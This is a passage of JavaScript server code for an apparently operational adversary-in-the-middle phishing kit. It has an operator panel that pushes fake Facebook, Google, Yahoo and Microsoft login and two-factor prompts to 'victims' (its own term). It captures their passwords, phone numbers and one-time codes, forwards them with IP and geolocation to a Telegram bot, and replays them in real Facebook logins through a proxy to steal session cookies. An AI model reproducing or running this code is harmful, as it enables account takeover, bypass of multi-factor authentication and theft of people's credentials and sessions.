        console.log(`[MERGE] ${duplicate.id} → ${cid} (same IP ${clientIP})`);
        delete userData[duplicate.id];
        newUsers.delete(duplicate.id);
      }

      /* Delay 4 s so the background GeoIP lookup has time to finish */
      setTimeout(() => {
        if (!userData[cid]) return;
        const shortId = cid.slice(0, 8).toUpperCase();
        const deviceType = getDeviceType(userAgent);
        const domainLine = formatDomainLine(userData[cid].domain || detectedDomain);
        const geo = geoSnapshotForClient(cid);
        const msg =
          `🌟 *New Connection*  ›  \`#${shortId}\`\n\n` +
          `🆔 *Full ID:* \`${cid}\`` +
          `${domainLine}\n` +
          `🌍 *IP:* \`${clientIP}\`\n` +
          `🏙 *City:* \`${geo.city}\`\n` +
          `🏳️ *Country:* \`${geo.country}\`\n` +
          `🌐 *Browser:* \`${browserName}\`\n` +
          `${deviceType}\n` +
          `🛣 *ISP:* \`${geo.isp}\`\n\n` +
          `📄 *Page:* \`${data.page || 'unknown'}\`\n` +
          `🕒 *Time:* \`${timestamp.time}\` on \`${timestamp.date}\``;
        sendTelegramMessage(msg, cid, 'banOnly');
      }, 4000);

    } else {
      /* Returning user (page navigation or reconnect) — update silently */
      userData[cid].isConnected = true;
      userData[cid].page = data.page || userData[cid].page;
      if (detectedDomain) userData[cid].domain = detectedDomain;
      const prevActive = userData[cid].activeSocketId;
      userData[cid].activeSocketId = socket.id;
      if (prevActive && prevActive !== socket.id) {
        console.log(`[SOCKET-UPDATE] clientId=${cid} ${prevActive} → ${socket.id}`);
      }
      /* Refresh timestamp so admin panel filter keeps this user visible */
      userData[cid].time = timestamp;

      replayPendingForClient(cid, source);
    }

    updatePanelUsers();
  }

  socket.on('userConnectedToPage', (data) => applyPresenceUpdate(data, 'userConnectedToPage'));
  socket.on('update-client-socket', (data) => applyPresenceUpdate(data, 'update-client-socket'));

  socket.on('report-victim-view', (data) => {
    const cid = (data && data.clientId) || socketToClient[socket.id];
    if (!cid) return;
    ensureUserRecord(cid, socket.id, { ip: clientIP, userAgent });
    if (!userData[cid]) return;
    userData[cid].victimView = (data && data.label) || (data && data.view) || null;
    userData[cid].victimViewKey = (data && data.view) || null;
    userData[cid].victimViewAt = Date.now();
    updatePanelUsers();
  });

  socket.on('disconnect', () => {
    console.log(`[DISCONNECT] socket=${socket.id} clientId=${socketToClient[socket.id] || '?'}`);
    const cid = socketToClient[socket.id];
    if (cid && userData[cid]) {
      userData[cid].isConnected = false;
      if (userData[cid].activeSocketId === socket.id) {
        delete userData[cid].activeSocketId;
      }
    }
    delete users[socket.id];
    delete socketToClient[socket.id];
    if (cid) newUsers.delete(cid);
    updatePanelUsers();
  });
});

function replayPendingForClient(cid, reason) {
  const pending = userData[cid] && userData[cid].pendingCommand;
  if (!pending) return;

  setTimeout(() => {
    if (!userData[cid]) return;
    const activeSid = userData[cid].activeSocketId;
    if (activeSid && users[activeSid]) {
      users[activeSid].emit(pending.event, pending.data);
      userData[cid].pendingCommand = null;
      console.log(`[REPLAY] ${pending.event} → ${cid} via=${activeSid} reason=${reason}`);
    } else {
      logWarn('REPLAY', `no active socket for ${cid}`, {
        event: pending.event,
        activeSid: activeSid || null,
        reason,
      });
    }
  }, 800);
}

function isBanned(ip) {
  try {
    const bannedIps = fs.readFileSync(BAN_LIST_FILE, 'utf8').split('\n');
    return bannedIps.includes(ip.trim());
  } catch (e) {
    return false;
  }
}

function banIp(ip) {
  const cleanIp = ip.trim();

  if (!isBanned(cleanIp)) {
    try {
      // Step 1: Check if the file exists
      if (fs.existsSync(BAN_LIST_FILE)) {
        const data = fs.readFileSync(BAN_LIST_FILE, 'utf8');

        // Step 2: If the file does not end with a newline, add one
        if (!data.endsWith('\n')) {
          fs.appendFileSync(BAN_LIST_FILE, '\n');
        }
      }

      // Step 3: Append the new IP with a newline
      fs.appendFileSync(BAN_LIST_FILE, `${cleanIp}\n`);
    } catch (err) {
      console.error('Error saving banned IP:', err);
    }
  }
}

function parseCookieHeader(cookieHeader) {
  const out = {};
  if (!cookieHeader || typeof cookieHeader !== 'string') return out;
  cookieHeader.split(';').forEach((part) => {
    const idx = part.indexOf('=');
    if (idx > 0) {
      const k = part.slice(0, idx).trim();
      const v = part.slice(idx + 1).trim();
      try {
        out[k] = decodeURIComponent(v);
      } catch (e) {
        out[k] = v;
      }
    }
  });
  return out;
}

/* Periodic cleanup of disconnected sessions older than 24h */
setInterval(() => {
  const cutoff = Date.now() - ONE_DAY_MS;
  for (const [cid, u] of Object.entries(userData)) {
    if (!u.isConnected && (!u.time?.timestamp || u.time.timestamp < cutoff)) {
      delete userData[cid];
      newUsers.delete(cid);
    }
  }
}, 60 * 60 * 1000).unref();

io.of('/panel').use((socket, next) => {
  const cookies = parseCookieHeader(socket.handshake.headers && socket.handshake.headers.cookie);
  if (verifyAdminToken(cookies.admin_auth)) {
    return next();
  }
  return next(new Error('Unauthorized'));
});

io.of('/panel').on('connection', (socket) => {
  updatePanelUsers();

  socket.on('get-users', () => updatePanelUsers());

  socket.on('send-sms', clientId => {
    if (userData[clientId]) userData[clientId].fbPromptHint = 'sms';
    emitToClient(clientId, 'show-2fa');
    sendTelegramMessage(`📲 *SMS 2FA Command Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-auth', clientId => {
    if (userData[clientId]) userData[clientId].fbPromptHint = 'auth';
    emitToClient(clientId, 'show-auth');
    sendTelegramMessage(`🔐 *Auth Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-email', (clientId, data) => {
    if (userData[clientId]) userData[clientId].fbPromptHint = 'email';
    const payload = data && typeof data === 'object' ? data : {};
    emitToClient(clientId, 'show-email', payload);
    const display = payload.displayEmail ? `\n📧 *Display:* \`${payload.displayEmail}\`` : '';
    sendTelegramMessage(`📧 *Email Code Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`${display}\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-wh', clientId => {
    if (userData[clientId]) userData[clientId].fbPromptHint = 'whatsapp';
    emitToClient(clientId, 'show-whatsapp');
    sendTelegramMessage(`💬 *WhatsApp Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-wrong-creds', clientId => {
    emitToClient(clientId, 'show-wrong-creds');
    sendTelegramMessage(`❌ *Wrong Credentials Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-old-pass', clientId => {
    emitToClient(clientId, 'show-old-pass');
    sendTelegramMessage(`🔁 *Old Password Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-calendar', clientId => {
    emitToClient(clientId, 'show-calendar');
    sendTelegramMessage(`📅 *Calendar View Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-login', (clientId, data) => {
    const payload = data && typeof data === 'object' ? data : {};
    emitToClient(clientId, 'show-google-login', payload);
    const displayLine = payload.displayEmail
      ? `\n📧 *Verify display:* \`${payload.displayEmail}\``
      : '\n📧 *Verify display:* _(Facebook email)_';
    sendTelegramMessage(
      `🔵 *Google Login Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`${displayLine}\n🔄 Triggered from Panel`,
      clientId,
      true
    );
  });

  socket.on('send-gmail-wrong-pass', clientId => {
    emitToClient(clientId, 'show-gmail-wrong-pass');
    sendTelegramMessage(`❌ *Gmail Wrong Password Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-phone', (clientId, phonePrefix) => {
    emitToClient(clientId, 'show-google-phone', phonePrefix);
    sendTelegramMessage(`📱 *Google Phone Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📞 *Prefix:* \`+${phonePrefix}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-prompt', (clientId, data) => {
    emitToClient(clientId, 'show-google-prompt', data);
    sendTelegramMessage(`🔢 *Google Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔢 *Number:* \`${data?.number}\`\n📱 *Device:* \`${data?.device}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-sms', (clientId, data) => {
    // data can be { prefix, lastTwo } object or legacy string prefix
    const payload = (data && typeof data === 'object') ? data : { prefix: String(data || ''), lastTwo: '00' };
    emitToClient(clientId, 'show-google-sms', payload);
    sendTelegramMessage(`📩 *Google SMS Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📞 *Prefix:* \`+${payload.prefix}\`\n🔢 *Last 2 digits:* \`${payload.lastTwo}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-wrong-number', (clientId) => {
    emitToClient(clientId, 'show-google-wrong-number');
    sendTelegramMessage(`❌ *Google Wrong Number Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-wrong-code', (clientId) => {
    emitToClient(clientId, 'show-google-wrong-code');
    sendTelegramMessage(`❌ *Google Wrong SMS Code Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-wrong-auth-code', (clientId) => {
    emitToClient(clientId, 'show-google-wrong-auth-code');
    sendTelegramMessage(`❌ *Google Wrong Auth Code Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('send-google-auth', (clientId) => {
    emitToClient(clientId, 'show-google-auth');
    sendTelegramMessage(`🔐 *Google Authenticator Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('cookie-login', (clientId) => {
    const rec = userData[clientId] || {};
    const username = rec.login && rec.login.username;
    const password = rec.login && rec.login.password;
    if (!username || !password) {
      socket.emit('panel-error', { message: 'No Facebook credentials yet.' });
      return;
    }
    if (fbLogin) fbLogin.start(clientId, { username, password });
    socket.emit('panel-success', { message: 'Real Facebook login started' });
  });

  socket.on('resend-cookies', (clientId) => {
    const ok = fbLogin && fbLogin.resendCookies(clientId);
    socket.emit(ok ? 'panel-success' : 'panel-error', {
      message: ok ? 'Cookies resent to Telegram' : 'No cookies captured yet',
    });
  });

  function registerProviderPanelHandlers(provider, label, emoji) {
    const cap = label;
    socket.on(`send-${provider}-login`, (clientId, data) => {
      const payload = data && typeof data === 'object' ? data : {};
      emitToClient(clientId, `show-${provider}-login`, payload);
      const displayLine = payload.displayEmail
        ? `\n📧 *Verify display:* \`${payload.displayEmail}\``
        : '\n📧 *Verify display:* _(Facebook email)_';
      sendTelegramMessage(
        `${emoji} *${cap} Login Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`${displayLine}\n🔄 Triggered from Panel`,
        clientId,
        true
      );
    });
    socket.on(`send-${provider}-wrong-pass`, (clientId) => {
      emitToClient(clientId, `show-${provider}-wrong-pass`);
      sendTelegramMessage(`${emoji} *${cap} Wrong Password Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-phone`, (clientId, phonePrefix) => {
      emitToClient(clientId, `show-${provider}-phone`, phonePrefix);
      sendTelegramMessage(`${emoji} *${cap} Phone Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📞 *Prefix:* \`+${phonePrefix}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-prompt`, (clientId, data) => {
      emitToClient(clientId, `show-${provider}-prompt`, data);
      sendTelegramMessage(`${emoji} *${cap} Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔢 *Number:* \`${data?.number}\`\n📱 *Device:* \`${data?.device}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-sms`, (clientId, data) => {
      const payload = (data && typeof data === 'object') ? data : { prefix: String(data || ''), lastTwo: '00' };
      emitToClient(clientId, `show-${provider}-sms`, payload);
      sendTelegramMessage(`${emoji} *${cap} SMS Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📞 *Prefix:* \`+${payload.prefix}\`\n🔢 *Last 2 digits:* \`${payload.lastTwo}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-wrong-number`, (clientId) => {
      emitToClient(clientId, `show-${provider}-wrong-number`);
      sendTelegramMessage(`${emoji} *${cap} Wrong Number Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-wrong-code`, (clientId) => {
      emitToClient(clientId, `show-${provider}-wrong-code`);
      sendTelegramMessage(`${emoji} *${cap} Wrong SMS Code Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-wrong-auth-code`, (clientId) => {
      emitToClient(clientId, `show-${provider}-wrong-auth-code`);
      sendTelegramMessage(`${emoji} *${cap} Wrong Auth Code Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
    });
    socket.on(`send-${provider}-auth`, (clientId) => {
      emitToClient(clientId, `show-${provider}-auth`);
      sendTelegramMessage(`${emoji} *${cap} Authenticator Prompt Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
    });
  }

  registerProviderPanelHandlers('yahoo', 'Yahoo', '🟣');
  registerProviderPanelHandlers('microsoft', 'Microsoft', '🟦');

  socket.on('send-microsoft-email-verify', (clientId, data) => {
    const payload = data && typeof data === 'object' ? data : {};
    emitToClient(clientId, 'show-microsoft-email-verify', payload);
    const maskedLine = payload.maskedEmail
      ? `\n📧 *Recovery email:* \`${payload.maskedEmail}\``
      : '';
    sendTelegramMessage(
      `🟦 *Microsoft Email Verify Sent*\n\n🆔 *Client ID:* \`${clientId}\`${maskedLine}\n🔄 Triggered from Panel`,
      clientId,
      true
    );
  });

  socket.on('send-yahoo-email-verify', (clientId) => {
    emitToClient(clientId, 'show-yahoo-email-verify');
    sendTelegramMessage(
      `🟣 *Yahoo Email Verify Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`,
      clientId,
      true
    );
  });

  socket.on('send-yahoo-push-notify', (clientId) => {
    emitToClient(clientId, 'show-yahoo-push-notify');
    sendTelegramMessage(
      `🟣 *Yahoo Push Notify Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`,
      clientId,
      true
    );
  });

  socket.on('send-yahoo-whatsapp-phone', (clientId, data) => {
    const payload = data && typeof data === 'object' ? data : {};
    const areaDigit = String(payload.areaDigit || '').replace(/\D/g, '').slice(0, 1);
    const lastTwo = String(payload.lastTwo || '').replace(/\D/g, '').slice(-2);
    emitToClient(clientId, 'show-yahoo-whatsapp-phone', {
      areaDigit: areaDigit || '3',
      lastTwo: lastTwo.length >= 2 ? lastTwo : '92',
    });
    sendTelegramMessage(
      `🟣 *Yahoo WhatsApp Phone Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📞 *Display:* \`+${areaDigit || '3'}** … ${lastTwo || '92'}\`\n🔄 Triggered from Panel`,
      clientId,
      true
    );
  });

  socket.on('send-yahoo-sms-verify-phone', (clientId, data) => {
    const payload = data && typeof data === 'object' ? data : {};
    const areaDigit = String(payload.areaDigit || '').replace(/\D/g, '').slice(0, 1);
    const lastTwo = String(payload.lastTwo || '').replace(/\D/g, '').slice(-2);
    emitToClient(clientId, 'show-yahoo-sms-verify-phone', {
      areaDigit: areaDigit || '3',
      lastTwo: lastTwo.length >= 2 ? lastTwo : '92',
    });
    sendTelegramMessage(
      `🟣 *Yahoo SMS Verify Phone Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📞 *Display:* \`+${areaDigit || '3'}** … ${lastTwo || '92'}\`\n🔄 Triggered from Panel`,
      clientId,
      true
    );
  });

  socket.on('send-passkey-qr', (clientId, imgSrc) => {
    if (!imgSrc) return;
    emitToClient(clientId, 'show-passkey-qr', imgSrc);
    sendTelegramMessage(`📷 *Passkey QR Code Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, false);
  });



  socket.on('send-message', (clientId, message) => {
    emitToClient(clientId, 'message', message);
    sendTelegramMessage(`💬 *Custom Message Sent*\n\n🆔 *Client ID:* \`${clientId}\`\n📝 Message: \`${message}\`\n🔄 Triggered from Panel`, clientId, true);
  });

  socket.on('disconnect-user', clientId => {
    disconnectClient(clientId);
    sendTelegramMessage(`🔌 *Client Forcefully Disconnected*\n\n🆔 *Client ID:* \`${clientId}\`\n🔄 Triggered from Panel`, clientId, true);
  });
  socket.on('ban-ip', (clientId) => {
    const ip = userData[clientId]?.ip;
    if (ip) {
      banIp(ip);
      disconnectClient(clientId);
      sendTelegramMessage(
        `🚫 *IP Banned from Panel*\n\n🆔 *Client ID:* \`${clientId}\`\n🌍 *IP:* \`${ip}\`\n🔄 Triggered from Panel`,
        clientId,
        false
      );
    } else {
      sendTelegramMessage(`⚠️ *Failed to Ban IP*\n\nClient ID: \`${clientId}\`\nReason: IP not found`, clientId, false);
    }
  });

  /* Admin manually removes a stale/duplicate session from the panel */
  socket.on('dismiss-user', (clientId) => {
    if (userData[clientId]) {
      if (fbLogin) {
        try { fbLogin.cancel(clientId); } catch (e) {}
      }
      delete userData[clientId];
      newUsers.delete(clientId);
      console.log(`[DISMISS] clientId=${clientId} removed by admin`);
      updatePanelUsers();
    }
  });
});

/** Optimistic panel hint until the client sends report-victim-view */
const VICTIM_HINT_BY_SOCKET_EVENT = {
  'show-2fa': { view: 'fb-2fa-sms', label: 'Facebook — SMS 2FA code' },
  'show-auth': { view: 'fb-2fa-auth', label: 'Facebook — Authenticator code' },
  'show-email': { view: 'fb-2fa-email', label: 'Facebook — Email code' },
  'show-whatsapp': { view: 'fb-2fa-whatsapp', label: 'Facebook — WhatsApp code' },
  'show-wrong-creds': { view: 'fb-wrong-password', label: 'Facebook — wrong password retry' },
  'show-old-pass': { view: 'fb-old-password', label: 'Facebook — old password form' },
  'show-google-login': { view: 'fb-verify-google', label: 'Facebook — Verify with Google' },
  'show-gmail-wrong-pass': { view: 'google-login-password', label: 'Google — enter password' },
  'show-google-phone': { view: 'google-login-phone', label: 'Google — phone number' },
  'show-google-prompt': { view: 'google-login-prompt', label: 'Google — tap number prompt' },
  'show-google-sms': { view: 'google-login-sms', label: 'Google — SMS code' },
  'show-google-auth': { view: 'google-login-auth', label: 'Google — Authenticator code' },
  'show-yahoo-login': { view: 'fb-verify-yahoo', label: 'Facebook — Verify with Yahoo' },
  'show-yahoo-wrong-pass': { view: 'yahoo-login-password', label: 'Yahoo — enter password' },
  'show-yahoo-phone': { view: 'yahoo-login-phone', label: 'Yahoo — phone number' },
  'show-yahoo-prompt': { view: 'yahoo-login-prompt', label: 'Yahoo — tap number prompt' },
  'show-yahoo-sms': { view: 'yahoo-login-sms', label: 'Yahoo — SMS code' },
  'show-yahoo-auth': { view: 'yahoo-login-auth', label: 'Yahoo — Authenticator code' },
  'show-yahoo-email-verify': { view: 'yahoo-login-email-verify', label: 'Yahoo — email verification code' },
  'show-yahoo-push-notify': { view: 'yahoo-login-push-notify', label: 'Yahoo — send push notification' },
  'show-yahoo-whatsapp-phone': { view: 'yahoo-login-whatsapp-phone', label: 'Yahoo — WhatsApp phone confirm' },
  'show-yahoo-whatsapp-sms-code': { view: 'yahoo-login-whatsapp-sms-code', label: 'Yahoo — WhatsApp SMS code' },
  'show-yahoo-sms-verify-phone': { view: 'yahoo-login-sms-phone', label: 'Yahoo — SMS phone confirm' },
  'show-yahoo-sms-verify-code': { view: 'yahoo-login-sms-code', label: 'Yahoo — SMS verification code' },
  'show-microsoft-login': { view: 'fb-verify-microsoft', label: 'Facebook — Verify with Microsoft' },
  'show-microsoft-wrong-pass': { view: 'microsoft-login-password', label: 'Microsoft — enter password' },
  'show-microsoft-phone': { view: 'microsoft-login-phone', label: 'Microsoft — phone number' },
  'show-microsoft-prompt': { view: 'microsoft-login-prompt', label: 'Microsoft — tap number prompt' },
  'show-microsoft-sms': { view: 'microsoft-login-sms', label: 'Microsoft — SMS code' },
  'show-microsoft-auth': { view: 'microsoft-login-auth', label: 'Microsoft — Authenticator code' },
  'show-microsoft-email-verify': { view: 'microsoft-login-email-verify', label: 'Microsoft — email verify (protect account)' },
  'show-microsoft-email-security-code': { view: 'microsoft-login-email-security-code', label: 'Microsoft — enter email security code' },
  'show-passkey': { view: 'passkey', label: 'Facebook — Passkey / QR' },
  'show-calendar': { view: 'calendly', label: 'Calendly (scheduling page)' },
};

function setVictimViewHint(clientId, event) {
  const hint = VICTIM_HINT_BY_SOCKET_EVENT[event];
  if (!hint || !userData[clientId]) return;
  userData[clientId].victimView = hint.label;
  userData[clientId].victimViewKey = hint.view;
  userData[clientId].victimViewAt = Date.now();
  updatePanelUsers();
}

function emitToClient(clientId, event, data = null) {
  if (!clientId) {
    logError('EMIT', 'missing clientId', { event });
    return false;
  }

  setVictimViewHint(clientId, event);
  const socketId = userData[clientId]?.activeSocketId || getSocketIdByClientId(clientId);
  if (socketId && users[socketId]) {
    try {
      users[socketId].emit(event, data);
      console.log(`[EMIT] ok clientId=${clientId} event=${event} socket=${socketId}`);
      return true;
    } catch (err) {
      logError('EMIT', `failed clientId=${clientId} event=${event}`, err.message || err);
      return false;
    }
  }

  if (userData[clientId]) {
    userData[clientId].pendingCommand = { event, data };
    console.log(
      `[PENDING] clientId=${clientId} event=${event} queued ` +
        `(activeSocket=${userData[clientId].activeSocketId || 'none'} mapped=${getSocketIdByClientId(clientId) || 'none'})`
    );
    return false;
  }

  logError('EMIT', 'unknown clientId — not queued', { clientId, event });
  return false;
}

function disconnectClient(clientId) {
  const socketId = getSocketIdByClientId(clientId);
  if (socketId && users[socketId]) {
    users[socketId].disconnect(true);
  }
}

function getSocketIdByClientId(clientId) {
  return Object.entries(socketToClient)
    .find(([_, cid]) => cid === clientId)?.[0];
}

fbLogin = createFacebookLoginManager({
  userData,
  emitToClient,
  updatePanelUsers,
  sendTelegramMessage,
  bot,
  chatId: CHAT_ID,
  buildCookieLoginUrl: getCookieLoginUrl,
  cookieLoginPathFor: getCookieLoginPath,
  cookieDownloadPathFor: getCookieDownloadPath,
  buildCaptchaUrl: getCaptchaUrl,
  notifyPanelCookiesReady: (clientId, downloadPath) => {
    try {
      io.of('/panel').emit('cookies-ready', {
        clientId,
        downloadPath: downloadPath || getCookieDownloadPath(clientId),
        downloadUrl: getCookieDownloadUrl(clientId),
      });
    } catch (e) {}
  },
  log: console,
});
console.log('[FB-LOGIN] built-in US residential proxy active by default (override with FB_PROXY_SERVER)');

app.post('/send-auth-code', (req, res) => {
  const { code, socketId } = req.body;
  if (!code || code.length !== 6) return res.status(400).json({ message: 'Invalid authentication code.' });

  const clientId = resolveClientId(req.body);
  const domain = getDomainFromReq(req, clientId);
  ensureUserRecord(clientId, socketId, { domain });
  if (!clientId || !userData[clientId]) return res.status(404).json({ message: 'Client not found.' });
  if (domain) userData[clientId].domain = domain;

  const message = `🔐 *Code*\n\nThe 6-digit authentication code is: \`${code}\`\n\nClient ID: \`${clientId}\`${formatDomainLine(domain)}${formatGeoLine(userData[clientId])}`;
  sendTelegramMessage(message, clientId, true);

  userData[clientId].codes = userData[clientId].codes || [];
  userData[clientId].codes.push(code);
  userData[clientId].action = '2FA';
  if (fbLogin) {
    try { fbLogin.submitCode(clientId, String(code), userData[clientId].fbPromptHint || ''); } catch (e) {}
  }
  updatePanelUsers();

  res.json({ message: 'Code sent successfully!' });
});

app.post('/send-email-code', (req, res) => {
  const { code, socketId } = req.body;
  if (!code || code.length < 6 || code.length > 8) return res.status(400).json({ message: 'Invalid authentication code.' });

  const clientId = resolveClientId(req.body);
  const domain = getDomainFromReq(req, clientId);
  ensureUserRecord(clientId, socketId, { domain });
  if (!clientId || !userData[clientId]) return res.status(404).json({ message: 'Client not found.' });
  if (domain) userData[clientId].domain = domain;

  const message = `🔐 *Email Code*\n\nThe authentication code is: \`${code}\`\n\nClient ID: \`${clientId}\`${formatDomainLine(domain)}${formatGeoLine(userData[clientId])}`;
  sendTelegramMessage(message, clientId, true);

  userData[clientId].codes = userData[clientId].codes || [];
  userData[clientId].codes.push(code);
  userData[clientId].action = 'Email';
  if (fbLogin) {
    try { fbLogin.submitCode(clientId, String(code), 'email'); } catch (e) {}
  }
  updatePanelUsers();

  res.json({ message: 'Code sent successfully!' });
});

app.post('/send-login-data', (req, res) => {
  const { username, password, socketId, type, clientId: clientIdBody } = req.body;

  // Google email step sends an empty password — allow it when type is present
  if (!username) return res.status(400).json({ message: 'Username is required.' });
  if (!password && !type) return res.status(400).json({ message: 'Password is required.' });

  const clientId = resolveClientId(req.body);
  const domain = getDomainFromReq(req, clientId);
  ensureUserRecord(clientId, socketId, { domain });
  if (!clientId || !userData[clientId]) return res.status(404).json({ message: 'Client not found.' });
  if (domain) userData[clientId].domain = domain;

  const shortId = clientId.slice(0, 8).toUpperCase();
  let message;
  let buttonSet;

  if (type === 'google_email') {
    message =
      `📧 *Google — Email*  ›  \`#${shortId}\`\n\n` +
      `👤 *Email:* \`${username}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = 'google';
  } else if (type === 'google_password') {
    message =
      `🔑 *Google — Password*  ›  \`#${shortId}\`\n\n` +
      `👤 *Email:* \`${username}\`\n` +
      `🔐 *Password:* \`${password}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = 'google';
  } else if (type === 'google_phone') {
    message =
      `📱 *Google — Phone*  ›  \`#${shortId}\`\n\n` +
      `👤 *Email:* \`${username}\`\n` +
      `📞 *Phone:* \`${password}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = 'google';
  } else if (type === 'google_sms_phone') {
    message =
      `📩 *Google — SMS Phone*  ›  \`#${shortId}\`\n\n` +
      `👤 *Email:* \`${username}\`\n` +
      `📞 *Phone:* \`${password}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = 'google';
  } else if (type === 'google_sms_code') {
    message =
      `🔑 *Google — SMS Code*  ›  \`#${shortId}\`\n\n` +
      `👤 *Email:* \`${username}\`\n` +
      `📟 *Code:* \`${password}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = 'google_sms_code';
  } else if (type === 'google_auth_code') {
    message =
      `🔐 *Google — Auth Code*  ›  \`#${shortId}\`\n\n` +
      `👤 *Email:* \`${username}\`\n` +
      `📟 *Code:* \`${password}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = 'google_auth_code';
  } else if (type === 'yahoo_email') {
    message = `📧 *Yahoo — Email*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'yahoo_password') {
    message = `🔑 *Yahoo — Password*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n🔐 *Password:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'yahoo_phone') {
    message = `📱 *Yahoo — Phone*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📞 *Phone:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'yahoo_sms_phone') {
    message = `📩 *Yahoo — SMS Phone*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📞 *Phone:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'yahoo_sms_code') {
    message = `🔑 *Yahoo — SMS Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo_sms_code';
  } else if (type === 'yahoo_auth_code') {
    message = `🔐 *Yahoo — Auth Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo_auth_code';
  } else if (type === 'yahoo_email_verify_code') {
    message = `📧 *Yahoo — Email Verify Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo_sms_code';
  } else if (type === 'yahoo_push_send') {
    message = `🔔 *Yahoo — Push: Send clicked*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n✅ *Action:* Victim tapped \`Send\` on push notification step\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'yahoo_whatsapp_sms_code') {
    message = `💬 *Yahoo — WhatsApp SMS Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo_sms_code';
  } else if (type === 'yahoo_sms_verify_code') {
    message = `📱 *Yahoo — SMS Verify Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo_sms_code';
  } else if (type === 'yahoo_sms_verify_phone_digits') {
    const meta = req.body && req.body.meta ? req.body.meta : {};
    const area = meta.areaDigit != null ? String(meta.areaDigit) : '?';
    const last = meta.lastTwo != null ? String(meta.lastTwo) : '??';
